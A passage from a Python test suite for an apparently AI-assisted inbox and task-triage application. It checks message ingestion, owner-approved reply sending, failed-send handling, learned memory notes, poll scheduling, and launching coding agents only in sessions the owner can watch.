        self.assertTrue(all(server.store.get_message(o['message_id'])['TaskId'] for o in outs))            # ...and each was read, and put on its task
        self.assertEqual(len(asked), 2)

    def test_push_without_ai_files(self):
        out = c.post('/api/ingest/push', json={'wait': True, 'subject': 'automated provisioning notice 77', 'body': 'please add the new user',
                                               'from_email': 'apinotify@vendor.com', 'channel': 'api'}).json()
        # no brain is an explicit awaiting-triage error with a retry, not a filed 'nothing to do' (PW-040)
        self.assertEqual((out['status'], out['task_id']), ('error', None))

    def test_dispatch_validates(self):
        tid = c.post('/api/tasks', json={'Title': 'd'}).json()['taskId']
        self.assertEqual(c.post(f'/api/tasks/{tid}/dispatch', json={'agent': 'ghost'}).status_code, 422)
        self.assertEqual(c.post('/api/tasks/999999/dispatch', json={'agent': 'coding'}).status_code, 404)

    def test_message_dispatch_promotes_and_runs(self):
        """'Send to coding agent' from the timeline: a filed message (report/ignored mail)
        becomes a task carrying the message, then the agent runs on it."""
        out = c.post('/api/ingest/push', json={'wait': True, 'subject': 'Process Check - FAILED', 'body': 'Spendly export failed: LedgerBalance',
                                               'from_email': 'reports@vendor.com', 'channel': 'report'}).json()
        mid = out['message_id']
        self.assertIsNone(out['task_id'])
        self.assertEqual(c.get(f'/api/messages/{mid}').json()['Subject'], 'Process Check - FAILED')
        server.store.upsert_agent('coding', 'coding', 'cli', '{"cmd": "claude"}')
        # sending it to an agent opens a REAL session on the task - there is no pipe behind
        # any button, so the owner can always read, interrupt and answer what it is doing
        with mock.patch.object(server.hub_term, 'start_on_task', return_value={'sid': 's1'}) as d:
            r = c.post(f'/api/messages/{mid}/dispatch', json={'agent': 'coding', 'instruction': 'find why it failed'}).json()
        tid = r['taskId']
        self.assertEqual((r['ref'], r['dispatch']), (f'TQ-{tid:04d}', 'session'))
        self.assertEqual(d.call_args[0][1:5], (tid, 'coding', None, 'find why it failed'))   # your prompt is typed in
        self.assertEqual([m['MessageId'] for m in server.store.list_messages(tid)], [mid])
        # a second send reuses the task it already made instead of forking a new one
        with mock.patch.object(server.hub_term, 'start_on_task', return_value={'sid': 's1', 'existing': True}):
            self.assertEqual(c.post(f'/api/messages/{mid}/dispatch', json={'agent': 'coding'}).json()['taskId'], tid)
        self.assertEqual(c.post(f'/api/messages/{mid}/dispatch', json={'agent': 'ghost'}).status_code, 422)
        self.assertEqual(c.post('/api/messages/999999/dispatch', json={'agent': 'coding'}).status_code, 404)
        self.assertEqual(c.get('/api/messages/999999').status_code, 404)

    def test_not_mine_writes_memory_and_triage_reads_it(self):
        """'Not our task' has to TEACH, not just hide: the note lands in memory and the next
        message from that sender is classified with it in hand."""
        push = lambda i: c.post('/api/ingest/push', json={'wait': True, 
            'external_id': f'notmine{i}', 'subject': 'Resident refund request - Roe, Sam',
            'body': 'Attached is the check. Cash correction needs to be done.',
            'from_email': 'michelle.soto@example.org', 'channel': 'email'}).json()
        first = push(1)
        mid = first['message_id']
        # the SUGGESTION now leads with the topic, not the sender - this exact scenario is why:
        # a refund thread has a different resident in every subject and a different colleague
        # sending each one, so a sender-keyed verdict fires once and never again. The sender
        # scope is still there, and asking for it still phrases the note that way.
        self.assertEqual(c.get(f'/api/messages/{mid}/not-mine/suggest').json()['scope'], 'subject')
        suggested = c.get(f'/api/messages/{mid}/not-mine/suggest?scope=sender').json()['note']
        self.assertIn('michelle.soto@example.org', suggested)
        with teaching("Resident refund requests are other people's work, not yours"):
            out = c.post(f'/api/messages/{mid}/not-mine', json={'note': None, 'scope': 'sender'}).json()
        self.assertEqual((out['ok'], out['scope'], out['scopeKey']), (True, 'sender', 'michelle.soto@example.org'))
        self.assertEqual(suggested, out['note'])                     # the suggestion is what gets saved
        row = next(m for m in c.get('/api/feed').json()['data'] if m['MessageId'] == mid)
        self.assertEqual(row['MsgStatus'], 'ignored')
        self.assertIn('not ours', row['RouteReason'])
        # the note now rides into every later triage call for that sender
        from taskuary.ingest import notes_for
        notes = notes_for(server.store, {'from_email': 'MICHELLE.SOTO@example.org'})
        self.assertTrue(any('other people' in n for n in notes))
        seen = {}
        with mock.patch('taskuary.server._llm',
                        return_value=lambda sys_, usr_, **kw: seen.update(sys=sys_) or '{"intent": "fyi", "why": "not ours"}'):
            second = push(2)
        self.assertEqual((second['status'], second['task_id']), ('filed', None))
        self.assertIn('EVIDENCE', seen['sys'])
        self.assertIn('other people', seen['sys'])
        self.assertEqual(c.post('/api/messages/999999/not-mine', json={}).status_code, 404)
        self.assertEqual(c.post(f'/api/messages/{mid}/not-mine', json={'scope': 'weird'}).status_code, 422)

    def test_editing_a_draft_teaches_learned_md(self):
        """The README's promise, made true: your edit to a draft leaves a lesson behind - the draft against what went, citing the
        review, which the background reflection reads (learning.gather), and handed off the press to the one learn road (learning.from_card,
        2026-12-09); the press itself asks no model (the code judge, 2026-12-03)."""
        tid = c.post('/api/tasks', json={'Title': 'a question'}).json()['taskId']
        server.store.add_review({'TaskId': tid, 'Kind': 'draft', 'Status': 'pending', 'Reason': 'r',
                                 'DraftText': 'Dear sir, I will most certainly look into it.'})
        rid = next(r['ReviewId'] for r in c.get('/api/reviews', params={'status': 'pending'}).json()['data']
                   if r['TaskId'] == tid)
        from taskuary import memory
        from taskuary import learning
        asked = []
        fake = lambda sys_, usr, **kw: asked.append(usr) or json.dumps({'line': 'You drop formal openers.', 'subject': 'formal openers'})
        off = []
        with mock.patch('taskuary.llm.build_llm', return_value=fake), \
                mock.patch.object(learning, 'teach_soon', lambda st, *a, **kw: off.append(a)):
            r = c.post(f'/api/reviews/{rid}/decide', json={'verb': 'approve', 'final_text': 'On it.'})
        self.assertEqual(r.json()['status'], 'edited')            # the diff, not the verb, says edited
        self.assertEqual(asked, [])                                # ...and the press asks no model
        self.assertEqual([(k, src) for k, src, *_ in off], [('card_edited', f'rv{rid}')])   # its lesson is taught off the press
        self.assertIn('WHAT HE SENT INSTEAD:\nOn it.', off[0][2])
        from taskuary import episodes                              # the edit IS the lesson, citing the review, read by the reflection
        lesson = next(e[3] for e in episodes.build(server.store, '2000-01-01') if e[0] == f'rv{rid}')
        self.assertIn('Dear sir, I will most certainly look into it. WHAT HE SENT INSTEAD: On it.', lesson)
        # and a plain approve teaches nothing hot-path: it is aggregate confirmation, counted at reflection
        before = memory.rows(server.store, memory.INFERRED)
        server.store.add_review({'TaskId': tid, 'Kind': 'draft', 'Status': 'pending', 'Reason': 'r', 'DraftText': 'ok'})
        rid2 = next(r2['ReviewId'] for r2 in c.get('/api/reviews', params={'status': 'pending'}).json()['data']
                    if r2['TaskId'] == tid)
        with mock.patch('taskuary.llm.build_llm', return_value=fake):
            c.post(f'/api/reviews/{rid2}/decide', json={'verb': 'approve', 'final_text': None})
        self.assertEqual(memory.rows(server.store, memory.INFERRED), before)

    def test_ingest_status_heals_ghost_running(self):
        # a poll that died with the app used to leave 'running' behind forever - the timeline
        # banner showed "catching up" until someone edited the database
        server.store.set_setting('ingest_status', json.dumps(
            {'state': 'running', 'what': 'catching up on the last 3 days', 'at': '2020-01-01 00:00:00'}), 't')
        self.assertEqual(c.get('/api/ingest/status').json()['status']['state'], 'idle')
        # while a poll REALLY runs (the lock is held), running is reported faithfully
        server._POLL_BUSY.acquire()
        try:
            server.store.set_setting('ingest_status', json.dumps({'state': 'running', 'what': 'x'}), 't')
            self.assertEqual(c.get('/api/ingest/status').json()['status']['state'], 'running')
        finally:
            server._POLL_BUSY.release()
        self.assertEqual(c.get('/api/ingest/status').json()['status']['state'], 'idle')

    def test_second_poll_skips_while_one_runs_however_long(self):
        """The Image-#1 loop as a regression: a catch-up slower than the old 10-minute guard let
        the auto-sync start second polls forever. Now overlap is impossible for the process's
        lifetime, and the state still lands on idle."""
        import threading
        started, release, calls = threading.Event(), threading.Event(), []
        def slow_check(s): calls.append(1); started.set(); release.wait(10)
        with mock.patch('taskuary.ci.poll', slow_check),              mock.patch('taskuary.channels.poll_channels', lambda s, d, progress=None, **k: None):
            t = threading.Thread(target=server._poll_reports, kwargs={'what': 'catching up'}, daemon=True)
            t.start()
            self.assertTrue(started.wait(10))
            self.assertEqual(c.get('/api/ingest/status').json()['status']['state'], 'running')
            server._poll_reports(what='auto-sync')              # the 10-min timer firing mid-catch-up
            self.assertEqual(calls, [1])                        # skipped, not raced
            self.assertEqual(json.loads(server.store.get_settings()['ingest_status'])['what'],
                             'catching up')                     # and it did not rewrite the banner
            # (progress from the RUNNING poll appends to that text rather than replacing it -
            #  see _poll_reports._say; the skipped second poll writes nothing at all)
            release.set(); t.join(10)
        self.assertEqual(c.get('/api/ingest/status').json()['status']['state'], 'idle')

    def test_startup_catchup_asks_for_the_gap_not_the_ceiling(self):
        """Reopening an app closed ten minutes should not re-read three days of every mailbox -
        the catch-up window is the actual time closed, with startup_sync_days as the ceiling."""
        from datetime import datetime, timedelta
        src = server.store.save_source({'Channel': 'email', 'Address': 'gap@test.example', 'Active': 1}, 't')
        stamp = lambda h: (datetime.now() - timedelta(hours=h)).isoformat(sep=' ', timespec='seconds')
        try:
            server.store._exec('UPDATE source SET LastPolledAt=NULL', ())     # only this source speaks
            server.store._exec('UPDATE source SET LastPolledAt=? WHERE SourceId=?', (stamp(0.2), src))
            self.assertEqual(server._catchup_hours(3), 0)     # closed ten minutes: plain incremental
            server.store._exec('UPDATE source SET LastPolledAt=? WHERE SourceId=?', (stamp(8.75), src))
            # closed 8.75h asks for 8.75h plus the overlap - NOT a rounded-up 24 (2026-09-17)
            self.assertAlmostEqual(server._catchup_hours(3), 9.75, delta=0.2)
            server.store._exec('UPDATE source SET LastPolledAt=? WHERE SourceId=?', (stamp(30), src))
            self.assertAlmostEqual(server._catchup_hours(3), 31, delta=0.2)   # overnight and change
            server.store._exec('UPDATE source SET LastPolledAt=? WHERE SourceId=?', (stamp(24 * 10), src))
            self.assertEqual(server._catchup_hours(3), 72)    # a long holiday still caps at the setting
            server.store._exec('UPDATE source SET LastPolledAt=NULL', ())
            self.assertEqual(server._catchup_hours(3), 72)    # never polled: the full ceiling
        finally:
            server.store.delete_source(src)

    def test_learn_reflect_endpoint(self):
        with mock.patch('taskuary.llm.build_llm', return_value=None):
            self.assertEqual(c.post('/api/learn/reflect').json(), {'ok': True, 'reflected': False})
        with mock.patch('taskuary.llm.build_llm', return_value=lambda sys_, usr, **kw: '{"lines": []}'):
            self.assertTrue(c.post('/api/learn/reflect').json()['reflected'])

    def test_reviews_say_whether_the_channel_can_carry_a_reply(self):
        """A github draft with replies off offered Approve & send that could only bounce - the
        rows now carry CanSend, and the UI turns that button into 'No response required'."""
        push = c.post('/api/ingest/push', json={'wait': True, 'external_id': 'cansend1', 'subject': 'o/app#9 q',
                                                'body': '[issue by kai - association: NONE]\ncan you explain this?',
                                                'from_email': 'kai@users.noreply.github.com', 'channel': 'github'}).json()
        mid = push['message_id']
        c.post(f'/api/messages/{mid}/reply', json={'write': True})
        row = next(r for r in c.get('/api/reviews', params={'status': 'pending'}).json()['data'] if r['MessageId'] == mid)
        # github: his Send is the say-so (the owner, 2026-11-25) - no card switch over it; with no GitHub card set up, its Connect stands instead
        self.assertNotIn('replies are off', row['SendBlock']); self.assertTrue(row['CanSend'] or 'connected' in row['SendBlock'], row)
        push2 = c.post('/api/ingest/push', json={'wait': True, 'external_id': 'cansend2', 'subject': 'rota',
                                                 'body': 'can you explain the rota?', 'from_email': 'a@b.example',
                                                 'channel': 'email'}).json()
        c.post(f"/api/messages/{push2['message_id']}/reply", json={'write': True})
        row2 = lambda: next(r for r in c.get('/api/reviews', params={'status': 'pending'}).json()['data'] if r['MessageId'] == push2['message_id'])
        self.assertFalse(row2()['CanSend'])                    # no mailbox: its card says Connect email, never Send
        from taskuary.testing import mailbox
        mailbox(server.store)
        self.assertTrue(row2()['CanSend'])                     # a mailbox that sends: Send

    def test_a_reply_door_on_a_machines_notice_puts_nothing_on_the_table(self):
        """The owner, 2026-11-10: "reply by itself makes no sense on github". The row offers no Reply on a notice a machine sent
        (concierge.cannot), and the door says the same words to a page that still pressed one - nothing is drafted, nothing is held."""
        mid = server.store.add_message({'ExternalId': 'notice-reply', 'Channel': 'email', 'Subject': 'Run failed: CI - main', 'BodyText': 'The run failed.',
                                        'FromName': 'Code host', 'FromEmail': 'builds@codehost.example', 'Status': 'routed', 'SenderClass': 'automated'})
        before = len(server.store.list_reviews('pending'))
        r = c.post(f'/api/messages/{mid}/reply', json={'write': True})
        self.assertEqual(r.status_code, 422)
        self.assertIn('Nobody reads a reply', r.json()['detail'])
        self.assertEqual(len(server.store.list_reviews('pending')), before)

    def test_opening_a_reply_on_a_closed_thread_shows_the_draft_where_the_yes_happens(self):
        """TQ-0426: the last reply closed the task, the owner opened another on the same message -
        and the card asking for the yes said "already handled", because a pending review whose task
        is done is hidden from the queue. Answering again IS work: the task comes back, so one draft
        is visible to every surface, and a second click reuses it instead of stacking a new one."""
        tid = server.store.create_task({'Title': "Tess's question", 'Kind': 'reply', 'Status': 'done'}, 'test')
        mid = server.store.add_message({'TaskId': tid, 'ExternalId': 'closed-thread-reply', 'Channel': 'whatsapp',
                                        'Subject': '', 'BodyText': "So what's their move if it's free?",
                                        'FromName': 'Tess', 'FromEmail': 'tess@example.com', 'Status': 'routed'})
        rid = c.post(f'/api/messages/{mid}/reply', json={'write': True}).json()['reviewId']
        rows = c.get('/api/reviews', params={'status': 'pending'}).json()['data']
        self.assertIn(rid, [r['ReviewId'] for r in rows])
        self.assertEqual(server.store.get_task(tid)['Status'], 'waiting')
        self.assertEqual(c.post(f'/api/messages/{mid}/reply', json={'write': True}).json()['reviewId'], rid)

    def test_a_tasks_draft_says_who_it_answers_and_whether_its_channel_can_carry_it(self):
        """The walk's task card read its drafts from the task detail, which carried neither: every inbound reply said
        "To this conversation", and a Teams draft offered Send only to come back "not sent" (2026-10-07)."""
        tid = server.store.create_task({'Title': 'Import check', 'Kind': 'general', 'Status': 'open'}, 'test')
        mid = server.store.add_message({'TaskId': tid, 'ExternalId': 'td-from1', 'Channel': 'teams', 'SourceName': 'Ops chat',
                                        'Subject': 'Import', 'BodyText': 'did the import finish?', 'FromName': 'Gail Moreno',
                                        'Status': 'routed'})
        server.store.add_review({'TaskId': tid, 'MessageId': mid, 'Kind': 'draft', 'Status': 'pending', 'DraftText': 'yes'})
        server.store._exec('UPDATE task SET TrustedThrough=? WHERE TaskId=?', (10 ** 9, tid))   # ...a sender he trusts: a held task shows no card until Trust
        with mock.patch.object(server, '_can_send', return_value=False):
            rv = c.get(f'/api/tasks/{tid}').json()['reviews'][0]
        self.assertEqual((rv['FromName'], rv['Channel'], rv['SourceName']), ('Gail Moreno', 'teams', 'Ops chat'))
        self.assertIs(rv['CanSend'], False)

    def test_a_waiting_agent_can_ask_the_sender_and_leave_the_task_waiting(self):
        """Clarification is a separate reviewed reply, not the coding agent's final response. Sending
        it must leave the coding task open and any other pending review alone."""
        tid = server.store.create_task({'Title': 'Dashboard', 'Kind': 'coding', 'Status': 'in_progress'}, 'test')
        mid = server.store.add_message({'TaskId': tid, 'ExternalId': 'clarify1', 'Channel': 'email',
                                        'Subject': 'Dashboard', 'BodyText': 'Can you add the distribution spreadsheet?',
                                        'FromEmail': 'rachel@work.example', 'Status': 'routed'})
        # Keep another review on the task: the clarification must not overwrite/reuse it.
        other_id = server.store.add_review({'TaskId': tid, 'MessageId': mid, 'Kind': 'action',
                                            'Status': 'pending', 'DraftText': 'TASKUARY-PROPOSE {}'})
        q = 'Which distribution spreadsheet and which dashboard should I use?'
        out = c.post(f'/api/tasks/{tid}/clarify', json={'body': q, 'message_id': mid})
        self.assertEqual(out.status_code, 200)
        rid = out.json()['reviewId']
        self.assertNotEqual(rid, other_id)
        rv = server.store.get_review(rid)
        self.assertEqual((rv['Kind'], rv['DraftText'], rv['MessageId']), ('clarification', q, mid))
        with mock.patch.object(server.outbound, 'reply_to_message',
                               return_value={'channel': 'email', 'to': ['rachel@work.example']}):
            sent = c.post(f'/api/reviews/{rid}/decide', json={'verb': 'approve', 'final_text': q}).json()
        self.assertEqual(sent['status'], 'approved')
        self.assertEqual(server.store.get_task(tid)['Status'], 'waiting')

    def test_a_sender_question_needs_a_real_message_and_nonblank_text(self):
        tid = c.post('/api/tasks', json={'Title': 'local task', 'Kind': 'coding'}).json()['taskId']
        self.assertEqual(c.post(f'/api/tasks/{tid}/clarify', json={'body': 'Who owns this?'}).status_code, 422)
        self.assertEqual(c.post(f'/api/tasks/{tid}/clarify', json={'body': '   '}).status_code, 422)

    def test_a_failed_send_returns_the_review_to_the_queue(self):
        """The Image-#5 bug: a Teams send died on permissions but the card read 'approved' and
        the task closed - an answer that never left the machine, dressed as finished. Now the
        review comes back pending wearing the error, and approving again retries the send."""
        push = c.post('/api/ingest/push', json={'wait': True, 'external_id': 'sendfail1', 'subject': 'security app help',
                                                'body': 'can you check her accounts?', 'from_email': 'hr@work.example',
                                                'channel': 'whatsapp'}).json()
        mid = push['message_id']
        tid = c.post(f'/api/messages/{mid}/reply', json={'write': True}).json()['taskId']
        rid = next(r['ReviewId'] for r in c.get('/api/reviews', params={'status': 'pending'}).json()['data']
                   if r['MessageId'] == mid)
        with mock.patch.object(server.outbound, 'reply_to_message',
                               side_effect=RuntimeError('WhatsApp: the bridge is not paired')):
            out = c.post(f'/api/reviews/{rid}/decide', json={'verb': 'approve', 'final_text': 'All provisioned.'}).json()
        self.assertEqual(out['status'], 'pending')
        self.assertIn('not paired', out['send_error'])
        rv = server.store.get_review(rid)
        self.assertEqual(rv['Status'], 'pending')                        # back in the queue...
        self.assertIn('Not sent: WhatsApp', rv['Reason'])                # ...wearing the error, said once
        self.assertEqual(rv['DraftText'], 'All provisioned.')            # approve again = retry as-is
        self.assertNotEqual((server.store.get_task(tid) or {}).get('Status'), 'done')   # nothing finished
        # the channel fixed, the retry sends and closes for real
        with mock.patch.object(server.outbound, 'reply_to_message',
                               return_value={'channel': 'teams', 'to': ['hr@work.example']}):
            out2 = c.post(f'/api/reviews/{rid}/decide', json={'verb': 'approve', 'final_text': None}).json()
        self.assertEqual((out2['status'], out2['send_error']), ('approved', None))
        self.assertEqual(server.store.get_review(rid)['Status'], 'approved')

    def test_a_failed_send_keeps_the_way_to_fix_it(self):
        """"add one under Connections" with nothing to press (the walk click-through, 2026-10-17): a failure the owner can fix
        carries the place that fixes it, on the answer and in the envelope a reload reads."""
        mid = c.post('/api/ingest/push', json={'wait': True, 'external_id': 'sendfix1', 'subject': 'the cutover', 'body': 'still Thursday?',
                                               'from_email': 'ray@northwind.example', 'channel': 'whatsapp'}).json()['message_id']
        c.post(f'/api/messages/{mid}/reply', json={'write': True})
        rid = next(r['ReviewId'] for r in c.get('/api/reviews', params={'status': 'pending'}).json()['data'] if r['MessageId'] == mid)
        with mock.patch.object(server.outbound, 'reply_to_message', side_effect=server.outbound.Fixable('no mailbox', *server.outbound.MAIL)):
            out = c.post(f'/api/reviews/{rid}/decide', json={'verb': 'approve', 'final_text': 'Yes, Thursday.'}).json()
        self.assertEqual(out['send_fix']['href'], '#connections=Email')
        self.assertEqual(json.loads(server.store.get_review(rid)['Deliver'])['fix'], out['send_fix'])

    def test_a_malformed_attachment_path_is_a_404_not_a_500(self):
        # a stored Path with an embedded NUL made Path.resolve() raise OUTSIDE the try
        mid = server.store.add_message({'ExternalId': 'graph:BADP', 'Channel': 'email',
                                        'Subject': 'bad path', 'Status': 'filed'})
        aid = server.store.add_attachment({'MessageId': mid, 'ExternalId': 'badp:1', 'Name': 'x.png',
                                           'ContentType': 'image/png', 'Size': 1, 'Path': 'bad\x00path'})
        self.assertEqual(c.get(f'/api/attachments/{aid}').status_code, 404)

    def test_done_and_doc_save_persist(self):
        # Save on a doc is a real write-read roundtrip
        was = c.get('/api/doc/coding').json()['content']
        try:
            c.put('/api/doc/coding', json={'content': '# my coding rules v2'})
            self.assertEqual(c.get('/api/doc/coding').json()['content'], '# my coding rules v2')
        finally:
            c.put('/api/doc/coding', json={'content': was})
        # Done on a task persists AND resolves its pending reviews with it
        tid = c.post('/api/tasks', json={'Title': 'wrap me'}).json()['taskId']
        server.store.add_review({'TaskId': tid, 'Kind': 'draft', 'Status': 'pending', 'Reason': 'r'})
        c.patch(f'/api/tasks/{tid}', json={'Status': 'done'})
        self.assertEqual(c.get(f'/api/tasks/{tid}').json()['task']['Status'], 'done')
        self.assertFalse(any(r['TaskId'] == tid for r in c.get('/api/reviews', params={'status': 'pending'}).json()['data']))

    def test_live_runs_tail(self):
        tid = c.post('/api/tasks', json={'Title': 'live'}).json()['taskId']
        rid = server.store.start_run(tid, 'coding', 'work it', 'owner')
        server.store.update_run(rid, {'TraceJson': json.dumps(
            [{'kind': 'prompt', 'detail': 'ignored'}] + [{'kind': 'live', 'detail': f'line {i}'} for i in range(5)])})
        row = next(r for r in c.get('/api/runs/live').json()['data'] if r['RunId'] == rid)
        self.assertEqual(row['tail'], ['line 2', 'line 3', 'line 4'])      # newest 3, prompts excluded
        server.store.update_run(rid, {'Status': 'done'}, finished=True)
        self.assertFalse(any(r['RunId'] == rid for r in c.get('/api/runs/live').json()['data']))

    def test_code_endpoint_opens_a_real_session_never_a_headless_run(self):
        """Nothing starts where it cannot be watched. /code was the last headless door: it now
        opens the same live session as every other way of putting a CLI on a task."""
        tid = c.post('/api/tasks', json={'Title': 'pick my CLI'}).json()['taskId']
        server.store.upsert_agent('codex', 'coding', 'cli', '{"cmd": "codex"}')
        with mock.patch.object(server.hub_term, 'start_on_task', return_value={'sid': 'x'}) as start:
            out = c.post(f'/api/tasks/{tid}/code', json={'agent': 'codex', 'model': 'gpt-5-codex',
                                                         'instruction': 'just the importer'}).json()
        self.assertEqual((out['start'], out['agent'], out['model']), ('session', 'codex', 'gpt-5-codex'))
        self.assertEqual(start.call_args[0][1:], (tid, 'codex', 'gpt-5-codex', 'just the importer', server.ACTOR))
        self.assertEqual(c.post(f'/api/tasks/{tid}/code', json={'agent': 'ghost'}).status_code, 422)

    def test_approving_a_draft_actually_answers_the_sender(self):
        """Approving used to file a verdict and stop - the person who wrote in never heard
        back. Approve IS send, in the original thread, and a failure says so on the task."""
        tid = c.post('/api/tasks', json={'Title': 'reply to Priya', 'Kind': 'reply'}).json()['taskId']
        mid = server.store.add_message({'TaskId': tid, 'ExternalId': 'graph:AAA', 'Channel': 'email',
                                        'SourceName': 'me@corp.com', 'Subject': 'PTO', 'FromEmail': 'priya@corp.com',
                                        'BodyText': 'am I covered monday?', 'Status': 'routed'})
        rid = server.store.add_review({'TaskId': tid, 'MessageId': mid, 'Kind': 'draft', 'Status': 'pending',
                                       'DraftText': 'Yes - covered, enjoy Monday.'})
        with mock.patch.object(server.outbound, 'send_email', return_value={'channel': 'email', 'to': ['priya@corp.com'],
                                                                           'threaded': True}) as send:
            out = c.post(f'/api/reviews/{rid}/decide', json={'verb': 'approve'}).json()
        self.assertEqual((out['sent']['channel'], out['sent']['threaded']), ('email', True))
        self.assertEqual(send.call_args[0][1], ['priya@corp.com'])            # to
        self.assertEqual(send.call_args[0][3], 'Yes - covered, enjoy Monday.')  # body
        self.assertEqual(send.call_args[0][4], 'AAA')                          # threaded on the Graph id
        # and when Graph refuses, the approved text is still on the task, marked NOT SENT
        rid2 = server.store.add_review({'TaskId': tid, 'MessageId': mid, 'Kind': 'draft', 'Status': 'pending',
                                        'DraftText': 'second try'})
        with mock.patch.object(server.outbound, 'send_email', side_effect=RuntimeError('mailbox not found')):
            out = c.post(f'/api/reviews/{rid2}/decide', json={'verb': 'approve'}).json()
        self.assertIn('mailbox not found', out['send_error'])
        self.assertTrue(any('NOT SENT' in cm['Body'] for cm in server.store.list_comments(tid)))

    def test_sending_a_reply_leaves_an_owner_created_task_open(self):
        """The owner, 2026-10-18: "sending and closing are two steps, never automatic" - it closed here on the send (2026-09-24);
        now the reply goes and the task waits for Mark done, which then closes it."""
        tid = c.post('/api/tasks', json={'Title': 'importer down', 'Kind': 'coding'}).json()['taskId']
        server.store.update_task(tid, {'Status': 'waiting'}, 'agent')
        mid = server.store.add_message({'TaskId': tid, 'ExternalId': 'graph:BBB', 'Channel': 'email',
                                        'SourceName': 'me@corp.com', 'FromEmail': 'ap@client.com',
                                        'BodyText': 'nothing imported', 'Status': 'routed'})
        rid = server.store.add_review({'TaskId': tid, 'MessageId': mid, 'Kind': 'draft_reply', 'Status': 'pending',
                                       'DraftText': 'Running again - a bad date had stopped it.'})
        with mock.patch.object(server.outbound, 'send_email', return_value={'channel': 'email', 'to': ['ap@client.com']}):
            c.post(f'/api/reviews/{rid}/decide', json={'verb': 'approve'})
        self.assertEqual(server.store.get_task(tid)['Status'], 'waiting')
        c.patch(f'/api/tasks/{tid}', json={'Status': 'done'})                                   # Mark done
        self.assertEqual(server.store.get_task(tid)['Status'], 'done')
        self.assertNotIn('stay:open', server.store.get_task(tid)['Tags'] or '')                 # ...and the mark comes off with it

    def test_mine_makes_a_task_for_the_owner_with_nobody_dispatched(self):
        """An ADP "approve this workflow" mail is real work and not an agent's. Filing it as
        nothing-to-do was the only option; now it becomes a task with your name on it, which
        the feed reads as needs-you, and no agent gets sent at it."""
        mid = server.store.add_message({'ExternalId': 'adp:1', 'Channel': 'email', 'SourceName': 'me@corp.com',
                                        'Subject': 'Action Needed: Pending Workflow Approval', 'FromEmail': 'noreply@adp.com',
                                        'SentAt': '2026-08-19 08:25', 'BodyText': 'Priya Raman needs your approval.',
                                        'Status': 'ignored'})
        out = c.post(f'/api/messages/{mid}/mine', json={}).json()
        t = server.store.get_task(out['taskId'])
        self.assertEqual((t['Kind'], t['Status'], t['Assignee']), ('task', 'open', server.ACTOR))
        self.assertIn('stay:open', t['Tags'])
        self.assertEqual(server.store.get_message(mid)['TaskId'], out['taskId'])   # off the filed pile
        self.assertEqual(server.store.list_runs(out['taskId']), [])                # nobody dispatched
        row = next(r for r in server.store.feed() if r['MessageId'] == mid)
        self.assertEqual((row['NeedsYou'], row['TaskId']), (1, out['taskId']))
        # clicking it twice must not spawn a second task
        self.assertEqual(c.post(f'/api/messages/{mid}/mine', json={}).json()['taskId'], out['taskId'])

    def test_promoting_a_filed_fyi_writes_visible_memory_evidence(self):
        """The promotion always fed the AI learning pass, but Settings -> Memory stayed empty.
        The MEMORY badge on the button must describe a concrete, immediately readable record."""
        mid = server.store.add_message({'ExternalId': 'promoted-fyi-memory', 'Channel': 'email',
                                        'Subject': 'Avid import failed', 'FromEmail': 'tova@vendor.example',
                                        'SentAt': '2026-09-02 11:41', 'BodyText': 'The bank import errored.',
                                        'Status': 'filed'})
        with teaching('Failed bank imports are real work for you, even from a machine'):
            out = c.post(f'/api/messages/{mid}/mine', json={}).json()
        # ...readable as a line in LEARNED.md, about the topic it was given on, citing the mail (memorylines, 2026-10-27)
        from taskuary import memory
        made = [l for l in memory.lessons(server.store) if l['ev'] == f'msg{mid}']
        self.assertEqual([l['kind'] for l in made], ['made_task'])
        self.assertEqual(made[0]['text'], 'Failed bank imports are real work for you, even from a machine')
        # ...one press acts once (the owner, 2026-11-24): an episode on the Memory page, not yet a line every reader takes
        self.assertNotIn(made[0]['text'], server.store.get_doc('learned'))
        self.assertEqual(server.store.get_message(mid)['TaskId'], out['taskId'])

    def test_promoting_one_report_run_is_not_a_standing_order_for_the_report(self):
        """A report's subject is the same every day, so a topic note from sending ONE run to an agent made every later run a task."""
        mid = server.store.add_message({'ExternalId': 'report:1:2026-09-29 10:04', 'Channel': 'report', 'SourceName': 'Daily Digest',
                                        'Subject': 'Daily Digest - an agent ran a prompt - 49 lines', 'SentAt': '2026-09-29 10:04',
                                        'BodyText': 'Top 15 list.', 'Status': 'filed'})
        from taskuary import memory
        with teaching('never written'):
            c.post(f'/api/messages/{mid}/mine', json={})
        self.assertEqual([l for l in memory.lessons(server.store) if l['ev'] == f'msg{mid}'], [])

    def test_a_report_run_promoted_as_standing_is_learned(self):
        mid = server.store.add_message({'ExternalId': 'report:2:2026-09-29 10:04', 'Channel': 'report', 'SourceName': 'Weekly Digest',
                                        'Subject': 'Weekly Digest - an agent ran a prompt - 12 lines', 'SentAt': '2026-09-29 10:04',
                                        'BodyText': 'Numbers.', 'Status': 'filed'})
        from taskuary import memory
        with teaching('The weekly digest is work you act on'):
            c.post(f'/api/messages/{mid}/mine', json={'standing': True})
        self.assertEqual(len([l for l in memory.lessons(server.store) if l['ev'] == f'msg{mid}']), 1)

    def test_a_taskless_fyi_reply_and_manual_edits_survive_reopening(self):
        mid = server.store.add_message({'ExternalId': 'teams:fyi-reply', 'Channel': 'teams',
                                        'ConversationId': 'chat-fyi', 'Subject': 'Team update',
                                        'FromName': 'Robin', 'BodyText': 'Taking today off.', 'Status': 'filed'})
        opened = c.post(f'/api/messages/{mid}/reply', json={'write': True}).json()
        rid = opened['reviewId']
        self.assertEqual(c.patch(f'/api/reviews/{rid}', json={'body': 'Feel better. Talk tomorrow.'}).status_code, 200)
        detail = c.get(f'/api/messages/{mid}/thread').json()
        self.assertEqual(detail['reviews'][0]['ReviewId'], rid)
        self.assertEqual(detail['reviews'][0]['DraftText'], 'Feel better. Talk tomorrow.')
        self.assertEqual(next(r for r in server.store.feed() if r['MessageId'] == mid)['HasDraft'], 1)


    def test_handoff_puts_his_own_words_on_one_card(self):
        tid = c.post('/api/tasks', json={'Title': 'AD account for Erin'}).json()['taskId']
        with mock.patch('taskuary.capabilities.can_send', return_value=True), mock.patch.object(server.outbound, 'send_email') as send:
            out = c.post(f'/api/tasks/{tid}/handoff', json={'to': 'ray@northwind.example', 'text': 'take this please'}).json()
        rv = server.store.get_review(out['review'])
        self.assertEqual((rv['DraftText'], json.loads(rv['Deliver'])['to'], send.called), ('take this please', ['ray@northwind.example'], False))
        # a chat hand-off needs somewhere to go: nobody named and no chat it came from
        with mock.patch('taskuary.capabilities.can_send', return_value=True):
